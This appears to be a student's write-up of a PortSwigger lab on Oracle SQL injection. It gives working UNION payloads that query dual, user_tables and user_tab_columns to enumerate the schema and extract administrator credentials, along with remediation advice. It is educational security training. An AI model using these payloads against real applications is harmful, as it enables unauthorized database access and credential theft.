# Lab 06 — SQL Injection: Listing Database Contents on Oracle

| Field | Details |
|---|---|
| Vulnerability | SQL injection |
| Difficulty | Practitioner |
| Objective | Identify the user table and retrieve the lab administrator's credentials |
| Injection point | The <code>category</code> query parameter |
| Database syntax | Oracle SQL |

## Overview

This lab uses Oracle's data dictionary views to identify tables and columns. Unlike the non-Oracle exercise, the workflow uses <code>user_tables</code> and <code>user_tab_columns</code> to inspect objects owned by the current database user.

Oracle SELECT statements in this context require a FROM clause. The built-in <code>dual</code> table is used for simple UNION compatibility checks.

## Tools

- Browser with FoxyProxy
- Burp Suite Community Edition
- Repeater

## Procedure

1. Open the lab, select a category, and capture the request.
2. Send the request to Repeater and locate the <code>category</code> parameter.
3. Determine the original query's column count. This lab uses two columns.
4. Test a two-column UNION query with <code>dual</code>.
5. Check which output columns accept text.
6. Query <code>user_tables</code> to find the lab's user table.
7. Query <code>user_tab_columns</code> to identify its username and password columns.
8. Use the discovered identifiers in the lab's intended UNION query.
9. Complete the administrator login objective and confirm the **Lab Solved** banner.

## Lab Payloads

Test the two-column UNION shape:

~~~sql
'+UNION+SELECT+NULL,NULL+FROM+dual--
~~~

Check text compatibility:

~~~sql
'+UNION+SELECT+'a','a'+FROM+dual--
~~~

List tables visible to the current schema:

~~~sql
'+UNION+SELECT+'a',table_name+FROM+user_tables--
~~~

List columns in the discovered user table:

~~~sql
'+UNION+SELECT+'a',column_name
FROM+user_tab_columns
WHERE+table_name='USERS_XXXX'--
~~~

Use the actual table and column names returned by your own lab instance. Oracle commonly stores unquoted object names in uppercase, so the metadata lookup uses uppercase identifiers.

## Why It Works

Oracle's data dictionary exposes metadata through views such as <code>user_tables</code> and <code>user_tab_columns</code>. These views describe objects accessible to the current schema.

The UNION query must still match the original query's number of columns and compatible data types. The <code>dual</code> table supplies a valid FROM source for simple SELECT statements.

## Security Impact

SQL injection can expose database structure and records available to the application account. If credentials are retrievable, the issue may lead to unauthorized account access. The scope depends on database privileges and application authorization controls.

## Root Cause and Remediation

Use parameterized queries and keep application database permissions minimal. Avoid exposing raw SQL errors and do not rely on obscurity of schema or table names.

## Evidence

<img width="1917" height="910" alt="PortSwigger lab completion screenshot" src="https://github.com/user-attachments/assets/ec7a72db-989c-421e-850c-874ffa84724b" />

## Key Takeaways

- Oracle data dictionary views provide metadata about database objects.
- <code>user_tables</code> and <code>user_tab_columns</code> are useful for inspecting the current schema.
- Oracle object-name casing can affect metadata lookups.

## Reference

[PortSwigger SQL injection cheat sheet](https://portswigger.net/web-security/sql-injection/cheat-sheet)
